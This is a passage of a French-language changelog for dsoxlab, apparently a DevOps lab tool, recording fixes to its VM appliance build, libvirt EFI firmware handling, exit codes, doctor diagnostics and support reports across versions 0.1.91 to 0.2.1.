  `|| dd` qui ne se déclenchait jamais a disparu, avec les 17 Gio qu'il écrivait
  quand il se déclenchait.

  `vm_name` **n'avait pas d'extension**, et Packer n'en ajoute aucune : les globs
  `*.qcow2` du contrôle de budget, des empreintes et de l'envoi n'auraient jamais
  vu le fichier. Le premier build local, qui a produit `dsoxlab-appliance-dev`,
  l'a prouvé.

  Le contrôle de taille testait la **limite dure de 2 Go**, donc il aurait laissé
  passer une image de 1,1 Gio le jour où le trim se recasse. C'est désormais un
  **budget de 800 Mio**, avec `qemu-img info` et `check` affichés, et une erreur
  qui dit où regarder.

- **`lsb_release` n'existe plus** dès que la tâche `standard` quitte le preseed, or
  `20-outils.sh` s'en servait pour le dépôt HashiCorp. Lu dans `/etc/os-release` à
  la place : sans cela le build aurait échoué net.

- **Dix défauts de plus, trouvés en jouant l'appliance plutôt qu'en relisant la
  recette.** Chacun échappait à tous les contrôles précédents, et le premier à lui
  seul rendait l'image inutilisable pour ceux à qui elle est destinée :

  **Le réseau ne survivait pas au changement d'hyperviseur.** L'installateur
  Debian fige le nom de l'interface qu'il a vue — `enp0s2` sous le QEMU qui
  construit l'image — et ce nom dérive de la position PCI de la carte. Sous
  VirtualBox, la carte s'appelle `enp0s17` : la configuration ne s'appliquait donc
  à rien. L'appliance importée démarrait avec `enp0s17 DOWN`, un `resolv.conf`
  sans le moindre `nameserver`, et un premier démarrage qui échouait sur
  « Temporary failure in name resolution ». Rien n'était installé : ni dsoxlab, ni
  les hyperviseurs, ni le bureau. Le réseau passe désormais par
  `systemd-networkd`, dont le `[Match]` **décrit** la carte (`en*`, `eth*`) au
  lieu de la nommer.

  **Le premier démarrage se marquait fait même quand tout avait échoué**, et la
  machine n'avait plus aucun moyen de se rattraper. Il dit maintenant ce qui a
  échoué, ne pose pas de marqueur, et recommence au démarrage suivant. Il attend
  aussi qu'un nom se résolve vraiment avant de commencer :
  `network-online.target` était atteinte sans qu'aucun bail DHCP soit pris, d'où
  les huit secondes du défaut ci-dessus.

  **Root héritait du `HOME` de student** pendant la construction (`sudo -E`),
  si bien que `terraform version` et `ansible-playbook --version` créaient un
  `~/.ansible` et un `~/.terraform.d` appartenant à root. Ansible refusait alors
  de démarrer pour l'apprenant, et dsoxlab rendait un `rc=5, Stats: {}` que rien
  ne reliait à la cause. Corrigé par `sudo -H`, avec une ceinture `chown`.

  **`ovmf` et `qemu-utils` manquaient** : sur Debian, tous deux ne sont que des
  *recommandations* de `qemu-kvm`, donc `--no-install-recommends` les écartait.
  Sans le premier, libvirt n'expose aucun firmware EFI et tout `provision`
  s'arrête net ; sans le second, il ne sait pas créer de volume qcow2. Trouvés en
  provisionnant pour de vrai depuis l'appliance — et le premier a été nommé en
  2,3 secondes par le garde-fou de l'issue #234.

  **Aucun pool libvirt `default`, aucune appartenance de groupe** : une Debian
  fraîche n'en définit ni l'un ni l'autre, donc `doctor --strict` sortait en 9 et
  `student` ne pouvait pas ouvrir `/dev/kvm`. Les deux sont posés au premier
  démarrage, ce qui est aussi la raison de son redémarrage final.

  **Le bureau n'avait pas de serveur X.** Même motif qu'`ovmf` et `qemu-utils`,
  pour la troisième fois : `xserver-xorg` est une *recommandation* de `xfce4` et
  de `lightdm`, jamais une dépendance, donc `--no-install-recommends` l'écartait.
  `/usr/bin/Xorg` n'existait pas, `lightdm` était « failed », et la machine
  arrivait sur une console malgré `graphical.target` — sans que rien ne relie ce
  symptôme à un paquet manquant. Le serveur et ses pilotes vidéo (`vmware` pour
  le contrôleur VMSVGA que présentent VirtualBox et VMware, `vesa` et `fbdev` en
  secours) sont désormais nommés explicitement.

  **`~/.ssh/config` n'incluait pas ce que dsoxlab y écrit.** `provision` dépose un
  `~/.ssh/config.d/<catalogue>.conf` et avertit, à chaque exécution, que rien ne
  le lit. L'`Include` est maintenant posé en tête du fichier, là où OpenSSH
  l'exige.

  **`start` déclarait « déjà provisionnée » une infrastructure inutilisable.**
  Il tranchait sur le seul state, donc une adresse suffisait. L'enchaînement qui
  suivait était absurde : `provision` sortait en 8 sur « les hôtes n'ont pas
  répondu : l'infrastructure existe, mais elle n'est pas utilisable en l'état »,
  et le `start` relancé juste après — donc relancé *parce que* rien ne répondait
  — annonçait « déjà provisionné, rien à reconstruire », avant d'échouer plus
  loin sur un `UNREACHABLE` brut d'Ansible que rien ne reliait à la cause. Il
  sonde désormais aussi le port 22 : une adresse n'est pas une machine. Rejouer
  `provision` ne coûte rien, puisqu'il reprend sans rien recréer, et il attend.

  **La console était noyée sous des erreurs `AF_VSOCK`**, une par rechargement de
  systemd, soit une dizaine de lignes rouges en cinq secondes pendant
  l'installation des paquets. Rien n'était cassé, mais rien ne le disait non
  plus. `systemd-ssh-generator` est maintenant neutralisé par un lien vers
  `/dev/null`, la façon documentée de le faire.

## [0.2.1] - 2026-09-25

### Ajouté

- **Une section `Remerciements` dans les deux README.** Trois personnes
  extérieures au projet ont remonté des défauts avec le diagnostic, et souvent le
  correctif. La section nomme **ce que chaque retour a changé** plutôt que de
  lister des pseudonymes : quatre versions viennent de
  [@cedric-ribier](https://github.com/cedric-ribier) (tailles de disque nominales,
  libvirt 8, l'agent Incus sur AlmaLinux avec l'attente réglable, et la
  virtualisation imbriquée nommée), le `conftest.py` qui bloquait en silence tous
  les labs `shell` vient de [@Gedd18](https://github.com/Gedd18), et deux labs dont
  l'état de départ était inutilisable de
  [@VictorVare](https://github.com/VictorVare).

  Un crédit qui dit ce qu'il a corrigé vaut mieux qu'une liste, et il apprend au
  lecteur suivant quel genre de rapport est utile.

## [0.2.0] - 2026-09-25

**Passage au produit.** Cette version n'ajoute aucun code : elle marque le
franchissement d'un jalon, dont la thèse a été écrite à son ouverture —

> un framework est un outil que son auteur sait utiliser, un produit est un outil
> qu'un inconnu peut installer, comprendre et diagnostiquer.

Soixante-onze issues y ont passé. Ce qui a changé n'est pas un décompte de
fonctionnalités : c'est que le chemin entre « j'ai trouvé ce dépôt » et « j'ai joué
un lab » n'a plus d'étape implicite, et que rien de vert n'affirme ce qu'il n'a pas
mesuré.

### Ce que le jalon a réellement livré

**Installer et démarrer.** `uv tool install dsoxlab` est ce que le README montre en
premier, `dsoxlab demo` donne un premier lab sans hyperviseur, sans catalogue à
cloner et sans conteneur, et `dsoxlab start` joue un lab de bout en bout en
**annonçant chaque étape avec la commande qui la rejoue seule** — la séquence est
du contenu, pas de la plomberie à cacher.

**Diagnostiquer.** `doctor` sépare ce que ce dépôt **exige** de ce qui ne fait que
l'informer, et un contrôle a trois issues, jamais deux : `ok`, `failed`, et
`unknown` quand la sonde elle-même n'a pas abouti. `--strict` le traduit en codes
`9` et `10`, distincts parce que le premier se répare et le second se remesure.
`dsoxlab support` produit un rapport anonymisé, et `--issue` le dépose là où il
doit arriver.

**Refuser de faire semblant.** C'est le fil de tout le jalon. Un `destroy` qui
laissait des machines debout sortait en 0 ; un `provision` qui perdait des hôtes
annonçait un succès ; un validator affirmait « tous les labs sont valides » d'un
catalogue qu'il n'avait pas lu en entier ; un contrôle requis peignait en rouge une
installation saine à cause de tailles de disque nominales. Chacun de ces cas a
désormais un code, un message et un test — et plusieurs de ces tests ont été
vérifiés en les faisant échouer.

**Contrat et intégration.** `schema_version: 1` gèle le contrat v1,
`meta.schema.json` et `lab.schema.json` sont publiés, `--json` est documenté champ
par champ, et les codes de sortie ont leur propre page, qui dit pour chacun le
geste qu'il appelle.

### Le critère d'acceptation, joué et non affirmé

> Un utilisateur qui n'a jamais vu le dépôt joue un lab de bout en bout en suivant
> uniquement le README, sans hyperviseur.

Fait, depuis le paquet publié, dans un `HOME` isolé, en tapant exactement ce que le
README montre : installation, `demo`, `course`, `run`, `challenge`, `hint`,
`check` — trois tests verts, 80/100, ce qui est le maximum que l'énoncé autorise
puisqu'il invite délibérément à prendre l'indice qui coûte 20 points.

### Ce qui a été délibérément laissé de côté

Les images de VM prêtes à l'emploi (#91) passent en 0.3.0. Non par manque
d'intérêt — un contributeur a construit une appliance qui fonctionne — mais parce
que leur coût est **récurrent** : construction, hébergement, provenance, mises à
jour de sécurité, et compatibilité avec chaque version d'hyperviseur. Ce que la
0.2.0 en a gardé est la part qui la sert : `doctor` nomme désormais l'absence de
virtualisation imbriquée au lieu d'envoyer son lecteur dans le BIOS qu'une machine
virtuelle n'a pas.

## [0.1.101] - 2026-09-25

### Ajouté

- **`dsoxlab start [<id>]` : la séquence, jouée *et montrée*** (issue #79). Pour
  commencer un lab, il fallait savoir dans quel ordre enchaîner des commandes dont
  aucune ne dit qu'elle en suppose une autre : le premier `run` d'un lab `vm` sur
  une infrastructure absente échoue, et l'apprenant doit deviner qu'il lui manquait
  `provision` — qui ne figure même pas dans la séquence du README.

  Cette commande avait été **révisée avant d'être écrite**, et sa révision gouverne
  sa forme. L'argument, tiré de l'issue : une commande qui enchaîne implicitement
  contexte, dépendances, provisionnement, services, préparation et session rend les
  échecs *plus* opaques — quand elle casse, l'utilisateur doit deviner laquelle des
  six étapes a lâché. C'est l'inverse de ce que ce jalon a passé son temps à faire.
  Et pour un outil pédagogique, **la séquence est du contenu** : voir une
  infrastructure se provisionner, puis un lab se préparer, puis une session
  s'ouvrir fait partie de ce que l'apprenant vient chercher, et de ce qu'il fera
  sans dsoxlab un jour.

  `start` n'avale donc pas la séquence, il l'**énonce**. Chaque étape est annoncée
  avec la commande unique qui la rejoue seule :

  ```
  Démarrage de l2-swap-management — 4 étapes, chacune annoncée avec sa commande.

  ▶ 1/4 · contexte actif  (dsoxlab use l2)
  ▶ 2/4 · prérequis  (dsoxlab doctor)
    16 contrôles requis, tous verts
  ▶ 3/4 · infrastructure  (dsoxlab provision)
  ▶ 4/4 · préparation et session  (dsoxlab run l2-swap-management)
  ```

  En cas d'échec, il nomme **l'étape qui a cassé et la commande qui la rejoue
  seule**, ne tente rien au-delà, et rend **le code de sortie de cette étape** —
  jamais un code inventé pour `start`. C'est le critère non négociable de l'issue,
  et deux tests le tiennent : chacun a été vérifié en le faisant échouer.

  Ce qu'il raccourcit, c'est la frappe et l'ordre à retenir, jamais la
  compréhension. Chaque commande unitaire fonctionne exactement comme avant.

  Trois points qui ont demandé une décision :

  - une étape qui **n'existe pas pour ce lab** est absente — un lab `shell` n'a
    aucune infrastructure, et « 3/4 · infrastructure — sautée » serait du bruit.
    Une étape qui **existe mais est déjà faite** reste annoncée et le dit. Le
    premier essai passait de 3 à 2 étapes au second appel, parce que le contexte
    était déjà posé : un total qui bouge est déroutant, et il cachait
    `dsoxlab use`, que l'apprenant doit connaître ;
  - `start` est **idempotent** : il lit le state Terraform et saute le
    provisionnement quand les hôtes déclarés ont déjà une adresse. Il ne sonde pas
    en SSH — une machine éteinte reste provisionnée, et « est-ce qu'elle répond »
    est la question de `status` ;
  - sans identifiant, il prend le lab que `next` suggère, calculé par le même
    service.

  Vérifié en vrai sur les deux runtimes, ce qu'exigent les critères
  d'acceptation : un lab `shell` du catalogue de démonstration, et un lab `vm` du
  catalogue Linux avec **aucune infrastructure** — trois VM montées en 38 secondes,
  `setup.yaml` joué, session ouverte, puis détruites.

  Cet essai réel a attrapé un défaut qu'aucun test unitaire ne pouvait voir :
  `_infra_prete()` lisait `labenv` à la racine de l'inventaire au lieu de
  `all.children.labenv`, si bien qu'il répondait toujours « à provisionner » et que
  la seconde exécution remontait une infrastructure déjà debout. Corrigé, avec les
  trois tests qui manquaient — ceux-là ne simulent plus la fonction qu'ils mesurent.

### Modifié

- **Le corps de `provision` est désormais une fonction sans verrou**
  (`provisionner()`). `run` prend le verrou d'écriture lui-même et le rend *avant*
  d'ouvrir la session interactive — sans quoi le `dsoxlab check` que l'apprenant
  tape dans ce sous-shell serait refusé par sa propre session. `start` prend donc
  le verrou pour la seule étape d'infrastructure, le rend, puis délègue à `run`. Le
  tenir de bout en bout l'aurait fait sortir en **7** sur son propre verrou, ce qui
  serait un comble pour une commande dont le but est de retirer des surprises. La
  commande `provision`, elle, est inchangée.

## [0.1.100] - 2026-09-25

### Corrigé

- **Un nom de réseau trop long pour le noyau est désormais refusé avant tout
  travail, et nommé** (issue #214). Le noyau Linux rejette un nom d'interface de
  plus de 15 caractères (`IFNAMSIZ` vaut 16, terminateur compris). Le template kvm
  packagé *calcule* le nom du pont : `virbr-` + le nom du réseau dont chaque
  `lab-` est retiré. `network: lab-kubernetes` donne donc `virbr-kubernetes`,
  seize caractères, et Terraform échouait sur :

  ```
  Error: Network Start Failed
  Network defined but failed to start: error creating bridge interface
  virbr-kubernetes: Numerical result out of range
  ```

  Ce message ne nomme ni le pont, ni la limite, ni le champ qui l'a produit — et
  le nom fautif n'apparaît **nulle part** dans le `meta.yml`, puisqu'il est dérivé.
  Pire : l'échec arrivait *après* le téléchargement de l'image de base, donc chaque
  essai coûtait une minute.

  `provision` refuse maintenant **avant `terraform init`**, donc avant de
  télécharger un provider ou une image, sort en `2` (`IMPOSSIBLE`), nomme le pont
  calculé avec sa longueur, et dit la longueur que le nom de réseau doit
  respecter. `doctor` joue le même contrôle, dans le tableau des requis, dès que le
  dépôt déclare des hôtes avec un provider local — un contrôle qui ne sonde rien et
  ne fait que compter des caractères, donc qui a toujours une réponse.

  Les deux règles de dérivation vivent désormais en Python, dans `infra/pont.py`,
  là où un contrôle peut les lire : `kvm` calcule le nom, `incus` emploie le nom du
  réseau tel quel (la limite s'applique alors sans la marge du `lab-`), et
  `outscale` ne crée aucune interface sur ce poste. Un `bridge_name` déclaré
  l'emporte, exactement comme le template le lit — sans quoi le contrôle refuserait
  un catalogue qui avait déjà contourné le problème.

  **Un test confronte la règle Python à l'expression HCL réellement écrite dans le
  template.** Deux définitions de « comment s'appelle le pont » finiraient par
  diverger, et la divergence resterait invisible jusqu'au prochain catalogue au nom
  long. C'est aussi ce test qui a attrapé une erreur de ma part : `replace` en HCL
  retire l'occurrence *où qu'elle soit*, donc `mon-lab-reseau` donne
  `virbr-mon-reseau`, et non `virbr-monreseau`.

  La remédiation annonce la **longueur cible** plutôt que le nombre de caractères
  à retirer : une troncature suggérée n'est un nom que personne ne veut, alors
  qu'une cible laisse l'auteur en choisir un qui ait du sens. `docs/contract-v1.*`
  documente maintenant la limite par provider, là où un auteur la cherche.

## [0.1.99] - 2026-09-25

### Modifié

- **Les prérequis nomment enfin l'outil que la ligne suivante utilise**
  (issue #202). Le README disait « Nécessite **Python 3.11+**. Rien à cloner, rien
  à compiler », puis installait trois lignes plus bas avec
  `uv tool install dsoxlab`. La documentation apprenant allait plus loin :
  « Python 3.11 ou plus récent, et c'est tout le prérequis. » Or le lecteur visé
  est précisément celui qui n'a ni `uv` ni `pipx` : quelqu'un qui découvre
  l'outil. Un README dont le but affiché est de supprimer les surprises en cachait
  une dans sa première promesse. Les deux sont désormais nommés, avec le lien vers
  l'installateur d'`uv`, en anglais et en français.

- **`CONTRIBUTING.md` ne décrit plus un fichier disparu depuis vingt-cinq
  versions, et n'exige plus l'inverse de ce que fait le dépôt** (issue #196). Deux
  affirmations étaient fausses :

  `src/dsoxlab/cli.py` y était nommé trois fois comme « l'unique point d'entrée ».
  C'est un paquet de **17 modules** depuis la 0.1.72. Le coût a été mesuré : une
  analyse externe du dépôt a *recommandé de découper `cli.py` en groupes de
  commandes* — travail achevé douze versions plus tôt — parce qu'elle avait lu
  cette page au lieu du code.

  La page affirmait aussi que « issues, pull requests, commentaires de code et
  messages de commit sont rédigés en anglais », alors que le code est commenté en
  français sur plusieurs milliers de lignes, comme les commits et les issues. La
  langue de travail est maintenant écrite telle qu'elle est : **le français à
  l'intérieur**, et bilingue ou anglais pour tout ce qui sort du dépôt — chaînes
  traduites par `_()` en EN et FR, documentation en fichiers appariés, journal et
  rapport de `support` en anglais parce qu'ils se comparent entre machines et se
  publient. Une contribution rédigée en anglais reste bienvenue, et la page le dit.

  Une règle de gouvernance que le dépôt contredit est pire qu'aucune règle : elle
  fait écrire du faux avec assurance.

## [0.1.98] - 2026-09-25

### Corrigé

- **Le rapport de `support` s'écrit désormais en anglais, quoi que dise
  `DSOXLAB_LANG`** (issue #227). Il était français, en dur :
  `### Environnement`, `### Outils externes`, `_Aucune trace enregistrée._`,
  `présent, version illisible`, et des libellés de lignes repris tels quels des
  clés du document, françaises elles aussi. Une session `DSOXLAB_LANG=en`
  obtenait donc un rapport français — et depuis la 0.1.86, `--issue` le dépose
  dans `bug_report.yml`, dont tous les libellés sont anglais.

  C'est exactement le raisonnement qui a mis le journal en anglais en 0.1.83,
  avec une condition de plus : **ce rapport est publié**. Il se cherche mot pour
  mot, se compare entre machines aux locales différentes, transporte déjà un
  journal anglais, et atterrit maintenant dans un formulaire anglais. Ce qui est
  publié ne suit pas la locale de celui qui l'a produit. La cohérence obtenue en
  0.1.83 s'arrêtait au milieu du fichier.

  Ce qui rendait la correction moins triviale qu'elle n'en a l'air : **les
  libellés de lignes *sont* les clés du document**, et ce document est
  `support --json`, un contrat pour les programmes. Renommer `systeme` en
  `system` pour corriger un affichage aurait cassé des consommateurs pour une
  raison sans rapport avec le défaut. Les deux sont donc séparés — les clés ne
  bougent pas d'un caractère, et une table de correspondance donne au rendu ses
  libellés anglais. Une clé absente de cette table est rendue telle quelle,
  délibérément : les noms d'outils viennent du système, et un champ nouveau vaut
  mieux affiché brut que caché.

  Les mots que dsoxlab fournit comme *valeurs* ont bougé aussi, car ils voyagent
  également dans le JSON : `aucun` → `none`, `présent, version illisible` →
  `present, version unreadable`, `inconnu` → `unknown` pour un shell qu'il ne
  sait pas nommer.

  Neuf tests tiennent la règle, en partageant la liste de mots français de
  `test_journal_en_anglais.py` — une seule définition de « ce mot n'existe qu'en
  français » pour les deux règles. Chaque garde-fou a été vérifié en le faisant
  échouer : un titre de section remis en français, le mot de la valeur absente
  remis en français, et une clé du document renommée font tous rougir la suite.

## [0.1.97] - 2026-09-25

### Corrigé

- **`validate-structure` voit désormais les labs qu'il ne pouvait pas charger**
  (issue #198). Il itérait sur `discover_labs()`, donc sur les **survivants**. Un
  `lab.yaml` qui levait au parsing n'était simplement pas dans cette liste : le
  validator validait les autres et n'en disait rien — un auteur pouvait lire
  « ✔ tous les labs sont valides » sur un catalogue amputé d'un lab entier.

  C'est le motif que le lot 0.1.84 a corrigé partout ailleurs : **un contrôle qui
  n'a pas pu regarder ne conclut pas au vert.** La documentation devait enseigner
  une règle pour le contourner — « `list-labs` d'abord, `validate-structure`
  ensuite » —, règle qu'un utilisateur n'aurait jamais dû avoir à connaître. Cette
  page ne le dit plus.

  Les deux moitiés de l'angle mort sont maintenant rapportées, sous **Labs que le
  moteur ne voit pas**, et elles font échouer la commande :

  - un `lab.yaml` **présent sur le disque que le moteur ne sait pas charger**, avec
    la cause et, quand le parseur les donne, la ligne et la colonne. Le message de
    PyYAML fait six lignes dont deux chemins absolus répétés ; le rapport garde la
    première ligne et la position, et le texte entier reste au journal que
    `dsoxlab support` collecte. Ce qu'il faut à l'auteur, c'est *où* regarder ;
  - un lab **déclaré dans `meta.yml: sections[].labs[]` sans `lab.yaml` à cet
    emplacement**. La découverte se fait par chemin : une telle entrée ne
    correspondait à rien, et personne n'était prévenu qu'on l'attendait. L'anomalie
    pointe le `meta.yml`, qui est le fichier à ouvrir — désigner un chemin qui
    n'existe pas n'aiderait personne.

  Un `schema_version` trop récent n'est **délibérément pas** repris ici : il a déjà
  son message, qui sait que la réparation est un dsoxlab plus récent et non une
  retouche du catalogue. Dire un seul défaut deux fois fait chercher deux causes.

  Nouvelle famille `catalog` dans le document `--json` et dans `counts`,
  documentée dans `docs/machine-output.*`. Les trois catalogues ont été
  revalidés : 86, 113 et 88 labs, `catalog: 0` partout.

## [0.1.96] - 2026-09-25

### Ajouté

- **`docs/exit-codes.fr.md` et sa version anglaise : toute la table, au même
  endroit** (issue #197). Un code de sortie est le contrat le plus dur que cet
  outil expose — ni schéma, ni version, ni message — et c'était la seule interface
  sans page. Un appelant devait parcourir la documentation commande par commande
  pour reconstituer la table.

  La page donne, pour chaque code, ce qu'il signifie **et le geste qu'il appelle**,
  parce que c'est la distinction autour de laquelle ces codes ont été conçus :
  `7` se réessaie (une autre invocation écrit, la cause est temporaire par
  nature), `9` se répare, `10` se remesure. Elle dit aussi ce que `1` et `2`
  séparent — « la réponse est non » de « la commande n'a pas pu s'exécuter » —,
  ce qui n'était écrit nulle part.

  Reliée depuis `docs/machine-output.*` et inscrite à l'index de la documentation.

### Modifié

- **Tous les codes de sortie vivent désormais dans un énuméré `ExitCode`**
  (`src/dsoxlab/exit_codes.py`, issue #197). Ils étaient dispersés : `locking.py`
  portait le 7, `inventory.py` le 8, `doctor.py` les 9 et 10, `_socle.py` un 127
  écrit en clair sans même une constante, et les codes 1 à 6 n'existaient nulle
  part ailleurs qu'aux points d'appel. Quatre ont été ajoutés dans la même
  journée, chacun dans le module qui en avait besoin. Rien n'empêchait
  d'attribuer deux fois la même valeur, et aucun test ne comparait les modules
  entre eux.

  Les cinq constantes historiques (`EXIT_LOCKED`, `EXIT_HOTES_INJOIGNABLES`,
  `EXIT_DOCTOR_REQUIS_KO`, `EXIT_DOCTOR_INDETERMINE`, `EXIT_INTERRUPTED`)
  deviennent des alias de l'énuméré. Leurs valeurs sont publiées et elles sont
  importées ailleurs : ranger une valeur n'est pas une raison de casser un
  import, et un test épingle chacune d'elles.

### Corrigé

- **Trois invariants sont désormais tenus par des tests, et chacun a été vérifié
  en le faisant échouer.** Une valeur en double dans un `IntEnum` ne lève pas —
  elle devient un alias silencieux, et deux causes distinctes parleraient alors
  d'un seul code, d'où la comparaison de `list(ExitCode)` à `__members__`. Chaque
  code doit figurer dans les **deux** pages de documentation, seul contrôle qui
  attrape un code ajouté sans un mot pour l'expliquer. Et aucun littéral au-delà
  de `4` ne peut être passé à `typer.Exit` dans `src/dsoxlab/` — le chemin même
  par lequel le 127 avait fini seul, sans documentation, dans `_socle.py`.

## [0.1.95] - 2026-09-25

### Modifié

- **`doctor` dit désormais *d'où* la virtualisation matérielle manque, et ne donne
  que la consigne qui s'applique** (issue #91). Quand `/dev/kvm` est absent, le
  détail disait : active VT-x/AMD-V dans le BIOS, **ou** la virtualisation
  imbriquée dans ton hyperviseur. Un seul message pour deux situations opposées,
  qui laissait le lecteur chercher quelle moitié le concernait — et qui envoyait la
  moitié d'entre eux dans le BIOS d'une machine qui n'en a pas, une machine
  virtuelle n'en ayant aucun.

  Le contrôle commence maintenant par regarder où il tourne, via
  `systemd-detect-virt --vm` puis, quand ce binaire manque — une image minimale
  s'en passe souvent — le drapeau `hypervisor` de `/proc/cpuinfo`. Dans une machine
  virtuelle, il annonce que l'imbrication n'est pas disponible, **nomme
  l'hyperviseur détecté**, et dit que le réglage vit sur l'hôte, cette machine
  éteinte, donc qu'il n'y a rien à chercher à l'intérieur. Sur une machine
  physique, il renvoie au BIOS ou au setup UEFI et retire la phrase sur
  l'imbrication.

  Quand aucune des deux sondes ne répond, le message historique reste : ne pas
  savoir n'autorise pas à choisir. C'est la règle de `unknown` sur un verdict,
  appliquée à la consigne plutôt qu'à l'état.

  Le verdict ne change pas — un `/dev/kvm` absent échoue toujours, et ne propose
  toujours aucun correctif exécutable, le geste appartenant à un humain machine
  éteinte. Ce qui change, c'est que la phrase est maintenant vraie pour celui qui
  la lit.

  Vérifié de bout en bout dans une vraie machine virtuelle dont le nœud
  `/dev/kvm` a été retiré, dans les deux langues : le détail nomme `kvm` comme
  hyperviseur et ne parle plus du BIOS.

### Corrigé

- **`doctor` lisait le nom du pool de stockage à deux endroits, dont un qui
  ignorait l'override du dépôt.** Le contrôle du pool libvirt dérivait son pool
  d'un `provider_config()` écrit sur place, là où le contrôle des ressources
  passait par `nom_du_pool()`. Les deux s'accordaient aujourd'hui, et c'est
  exactement le genre de duplication qui cesse de s'accorder sans que personne le
  remarque. Une seule fonction porte cette lecture, à côté du
  `local.storage_pool` du template Terraform.

## [0.1.94] - 2026-09-25

### Corrigé

- **`doctor` ne peint plus en rouge une installation saine à cause de tailles de
  disque nominales** (issue #209). Le contrôle `Ressources RAM / disque`
  additionnait les `disk_gb` + `extra_disk_gb` déclarés au `meta.yml` et
  comparait ce total à l'espace libre que libvirt annonce pour le pool. Or ces
  tailles sont **nominales** : les volumes qcow2 s'allouent à la demande. Le
  catalogue Linux déclare 65 Go pour 3,2 Go réellement occupés — mesurés par un
  utilisateur dont le `doctor` sortait rouge, en contrôle **requis**, sur une
  machine qui provisionnait ses labs sans le moindre accroc.

  Comparer un plafond théorique à une mesure ne prouve rien, et cette erreur-là
  était la plus bruyante : requise, rouge, sur une installation qui marche. Elle
  envoyait qui la lisait chercher un problème de disque inexistant, et lui
  apprenait à se méfier du seul contrôle censé être digne de confiance.

  Le chiffre reste — le pire cas dit quelque chose de vrai — mais il est annoncé
  comme un plafond (`jusqu'à 65 Go déclarés, alloués à la demande (qcow2)`) et ne
  décide plus du verdict. La RAM garde le sien : `MemAvailable` et la somme des
  `ram_mb` sont deux mesures de même nature, donc elles se comparent.

### Ajouté

- **Un pool vraiment plein est désormais nommé au moment où il échoue** (issue
  #209). Sans ce pendant, assouplir le contrôle ci-dessus aurait retiré un
  garde-fou sans le remplacer. libvirt rend `no space left on device` sans nommer
  ni le pool ni le geste ; `provision` le reconnaît maintenant, dit que les
  disques qcow2 grandissent à l'usage — donc qu'un pool qui suffisait hier peut
  manquer aujourd'hui — et affiche la commande qui montre ce qu'il reste.

  Cette commande nomme **le pool du dépôt**, lu dans
  `infra.providers.kvm.storage_pool`, et non un `default` supposé : une commande
  proposée qui vise le mauvais pool échoue dans les mains de qui la copie. Il en
  va de même, désormais, pour l'explication du `pool not found`.

  C'est la règle qu'a posée tout le lot #172 → #179, appliquée dans l'autre sens :
  un contrôle qui n'a pas pu regarder ne conclut jamais au vert — et un échec
  qu'on ne peut pas prédire se nomme là où il se produit vraiment.

## [0.1.93] - 2026-09-25

### Corrigé

- **`provision --host X` n'attend plus une réponse des hôtes qu'il n'a pas
  créés** (issue #246). L'output `hosts` du template Terraform dérive de
  `var.hosts`, donc de **tous** les hôtes déclarés au `meta.yml`, et non de ceux
  que l'apply vient de monter. La CLI y lisait la liste des machines à sonder :
  un ciblage réclamait donc une réponse à des machines qu'on avait explicitement
  demandé de ne pas créer.

  `provision --host` sortait en **8** à tous les coups dès qu'un dépôt déclare
  plus d'un hôte, c'est-à-dire presque toujours. L'option en devenait
  inutilisable là où elle sert le plus : on ne cible que pour éviter de monter
  une topologie entière, donc dans un contexte automatisé, où le code de sortie
  est lu.

  L'output garde son sens — la topologie déclarée avec ses adresses — et c'est la
  CLI, seule à savoir ce qu'elle a ciblé, qui restreint l'attente. Le message de
  fin dit désormais ce qui a été **vérifié** et sur quel total : annoncer
  « 1 hôte prêt » sur un dépôt qui en déclare trois laissait croire que les deux
  autres avaient été jugés.

  Trouvé en validant #234, où ce code 8 a d'abord été pris pour un échec du
  correctif du firmware.

## [0.1.92] - 2026-09-25

### Corrigé

- **`provision` fonctionne sur libvirt 8, 9 et 10** (issue #234). Le template
  laissait libvirt choisir le firmware EFI (`os.firmware = "efi"`). Ce choix
  automatique ne survit pas à la relecture du XML par le provider Terraform sur
  libvirt 8 : `.os.firmware` revient `null`, et l'apply échoue sur « Provider
  produced inconsistent result after apply », un message qui ne nomme ni la
  version, ni la cause, ni le geste.

  Le template **désigne** désormais son loader au lieu de le laisser choisir. Le
  chemin n'est pas écrit pour autant : il est **découvert** dans
  `virsh domcapabilities`, car il diffère selon la distribution
  (`/usr/share/OVMF/` sur Debian et Ubuntu, `/usr/share/edk2/` sur Fedora et
  Arch) et les variantes 2M/4M cohabitent. libvirt sait où sont ses firmwares, y
  compris en version 8, et le rapporteur de l'issue l'a prouvé en joignant son
  `domcapabilities`.

  Le loader retenu est celui **sans Secure Boot** : les variantes `.ms.fd` et
  `.secboot.fd` enrôlent les clés Microsoft, qui rejettent les kernels non signés
  par elles, et les images cloud bloquent alors dans `/init`. Seule la
  **destination** du NVRAM est déclarée, jamais `nv_ram.source`, qui déclenche le
  second bug décrit dans l'issue.

  Si aucun firmware utilisable n'est exposé, `provision` s'arrête en nommant le
  paquet à installer, plutôt que de laisser Terraform échouer sur une variable
  absente.

### Modifié

- **Le plancher libvirt redescend de 9.0 à 8.0.** Il avait été posé en 0.1.91
  parce que l'autoselect EFI échouait sous cette version. La cause ayant disparu,
  le maintenir aurait puni des postes pour un défaut qui n'existe plus : un seuil
  qui survit à sa raison exclut sans rien protéger, et devient une dette que plus
  personne n'ose lever.

  Les trois versions ont été **provisionnées pour de vrai**, et la VM devait
  **répondre en SSH**, pas seulement laisser Terraform se taire : **8.0** dans une
  VM Ubuntu 22.04, où le défaut avait d'abord été reproduit mot pour mot ;
  **9.0** dans une VM Debian 12, que personne n'avait jamais éprouvé ; **10.0**
  sur la machine de référence, avec les trois hôtes du catalogue Linux, chacun
  démarré en EFI et répondant en SSH et sudo. Rien en dessous de 8.0 n'a été
  éprouvé, et c'est la seule raison pour laquelle un plancher subsiste.

## [0.1.91] - 2026-09-25

### Ajouté

- **Les versions prises en charge sont déclarées, contrôlées et annoncées**
  (issue #234). Rien ne disait qu'une version de libvirt pouvait être trop
  ancienne. Sur libvirt 8.0, `provision` échoue parce que le firmware EFI choisi
  automatiquement ne survit pas à la relecture du XML par le provider Terraform,
  et l'erreur arrive en langage Terraform — « Provider produced inconsistent
  result after apply » — sans nommer ni la version, ni la cause, ni le geste.

  `doctor` refuse désormais une version inférieure à **libvirt 9.0** et dit
  pourquoi. Le plancher est **mesuré**, pas choisi par prudence : 10.0
  provisionne, vérifié en provisionnant une VM AlmaLinux 10 ; 8.0 échoue, tel que
  remonté. 9.x n'a été éprouvé par personne et passe au bénéfice du doute plutôt
  que d'exclure Debian 12 et AlmaLinux 9, qu'aucune mesure ne condamne. Le jour
